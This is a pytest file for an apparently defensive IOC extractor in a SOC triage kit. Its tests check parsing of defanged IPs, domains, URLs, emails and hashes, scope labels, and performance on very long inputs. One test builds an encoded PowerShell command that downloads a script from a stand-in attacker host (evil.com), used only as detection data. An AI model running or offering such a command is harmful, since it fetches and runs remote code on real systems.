import base64
import time

import pytest

from soc_triage_kit.alert import Alert, Event
from soc_triage_kit.iocs import decode_powershell, defang, extract, refang

MD5, SHA1, SHA256 = "0123456789abcdef" * 2, "0123456789abcdef0123" * 2, "0123456789abcdef" * 4


def scan(text, field="message", internal=()):
    iocs, _ = extract(Alert("t", [Event({field: text})]), internal)
    return {(i.type, i.value): i.scope for i in iocs}


@pytest.mark.parametrize(
    "text, expected",
    [
        ("from 8.8.8.8:443", ("ip", "8.8.8.8")),
        ("8[.]8[.]8[.]8", ("ip", "8.8.8.8")),
        ("client ::ffff:8.8.8.8", ("ip", "8.8.8.8")),
        ("to 2001:4860:4860::8888.", ("ip", "2001:4860:4860::8888")),
        ("hxxps[://]Evil[.]com/a", ("url", "https://Evil.com/a")),
        ("hxxps[://]Evil[.]com/a", ("domain", "evil.com")),
        ("query evil(dot)ru", ("domain", "evil.ru")),
        ("mail Bob[@]evil.com", ("email", "bob@evil.com")),
        (f"SHA1={SHA1.upper()}", ("sha1", SHA1)),
        (f"MD5={MD5},SHA256={SHA256}", ("md5", MD5)),
        (f"MD5={MD5},SHA256={SHA256}", ("sha256", SHA256)),
    ],
)
def test_found(text, expected):
    assert expected in scan(text)


@pytest.mark.parametrize(
    "text",
    [
        "version 5.1.22621.963",
        "999.1.1.1",
        "1.2.3.4.5",
        "at 12:30:45",
        "mac 00:1a:2b:3c:4d:5e",
        "std::string",
        "C:\\Windows\\System32\\cmd.exe",
        "invoice.docx and run.py and lib.so",
        "[System.IO.File]::ReadAllText",
        f"IMPHASH={MD5}",
        "0" * 32,
        SHA256 + "ab",
        "john.smith",
    ],
)
def test_not_an_indicator(text):
    assert scan(text) == {}


def test_unknown_tld_needs_a_domain_field():
    assert scan("portal.unusualtld") == {}
    assert ("domain", "portal.unusualtld") in scan("portal.unusualtld", field="dns.query")


def test_scopes():
    found = scan(
        "10.0.0.5 203.0.113.9 8.8.8.8 a.corp.com b.com c.example d.local", internal=("corp.com",)
    )
    assert found == {
        ("ip", "10.0.0.5"): "internal",
        ("ip", "203.0.113.9"): "reserved",
        ("ip", "8.8.8.8"): "public",
        ("domain", "a.corp.com"): "internal",
        ("domain", "b.com"): "public",
        ("domain", "c.example"): "reserved",
        ("domain", "d.local"): "internal",
    }


def test_internal_domain_does_not_match_a_lookalike():
    assert scan("evilcorp.com", internal=("corp.com",)) == {("domain", "evilcorp.com"): "public"}


def test_password_in_a_url_is_dropped():
    assert ("url", "https://evil.com/x") in scan("https://user:secret@evil.com/x")


def test_decoded_powershell_is_searched():
    script = "iwr http://evil.com/a.ps1"
    command = "powershell -nop -enc " + base64.b64encode(script.encode("utf-16-le")).decode()
    iocs, scripts = extract(Alert("t", [Event({"CommandLine": command})]))
    assert scripts == [script]
    assert ("domain", "evil.com") in {(i.type, i.value) for i in iocs}


def test_text_that_is_not_an_encoded_script():
    assert decode_powershell("powershell -ExecutionPolicy RemoteSignedRemoteSigned") == []
    assert decode_powershell("powershell -enc " + "A" * 21) == []


@pytest.mark.parametrize("value", ["https://evil.com/a.b?x=1", "8.8.8.8", "bob@evil.com"])
def test_defang_round_trip(value):
    assert "." not in defang(value).replace("[.]", "")
    assert refang(defang(value)) == value


@pytest.mark.parametrize(
    "text",
    [
        "a." * 50_000,
        "a" * 100_000,
        "1.1." * 25_000,
        "a:" * 50_000,
        "powershell " * 10_000,
        "a@" * 50_000,
        "http://" * 15_000,
        "-" * 100_000,
        "a-" * 50_000 + ".",
    ],
)
def test_long_hostile_input_is_fast(text):
    start = time.perf_counter()
    scan(text)
    assert time.perf_counter() - start < 5
